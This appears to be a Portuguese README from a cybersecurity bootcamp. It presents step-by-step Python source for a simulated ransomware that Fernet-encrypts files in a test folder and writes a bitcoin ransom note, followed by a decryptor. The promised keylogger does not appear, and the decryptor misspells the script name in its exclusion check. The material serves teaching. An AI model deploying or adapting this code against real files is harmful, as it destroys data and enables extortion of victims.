# ransomware e keylogger em python

Projeto feito durante o bootcamp Santander - cibersegurança do zero a prática.
O objetivo deste projeto foi simular como funcionam os malwares do tipo Ransomware e Keylogger em um ambiente controlado.

## Ransomware 
Para o teste do nosso ransomware primeiro criamos uma pasta chamada "test_files" que contém os arquivos "dados_confidenciais.txt" e "senhas.txt" que servirão de alvo para nosso malware.

Passo #1
importar dependências do nosso script:

```python
from cryptography.fernet import Fernet
import os
```
Passo #2
com as funções:
```python
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

def carregar_chave():
    return open("chave.key", "rb").read()
```
geramos e guardamos a chave que será usada para descriptografar os arquivos futuramente.

Passo #3
Criamos a função que irá criptografar o arquivo:
```python
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)
```
Passo #4
Criamos uma função para percorrer um diretório (pasta) e armazenar em uma lista os arquivos a serem criptografados.
```python
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
            for nome in arquivos:
                caminho = os.path.join(raiz, nome)
                if nome != "ransomware.py" and not nome.endswith(".key"):
                    lista.append(caminho)
    return lista 
```
Passo #5
Geramos uma função para enviar uma mensagem de resgate a vítima do nosso malware.
```python
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie 10 bitcoins para o endereço X com o comprovante!\n")
        f.write("Após confirmarmos o pagamento enviaremos a chave para a recuperação dos dados")
```
Passo #6
Para finalizar definimos uma função main para garantir que tudo será executado na ordem correta.
```python
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransomware executado! Arquivos criptografados!")

if __name__=="__main__":
    main()
```

Agora que os arquivos foram criptografados vamos para a descriptografia
Passo #1
```python
def carregar_chave():
    return open("chave.key","rb").read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)
    with open(arquivo,"wb") as file:
        file.write(dados_descriptografados)
```
a primeira função carrega a chave no arquivo "chave.key" e a segunda função descriptografa o arquivo

Passo #2
```python

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransonware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista
```
Aqui repetimos a função para encontrar os arquivos no diretório para eles serem descriptografados

Passo #3
```python
def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Arquivos restaurados com sucesso")

if __name__ == "__main__":
    main()
```
Para finalizar garantimos que tudo será executado corretamente.






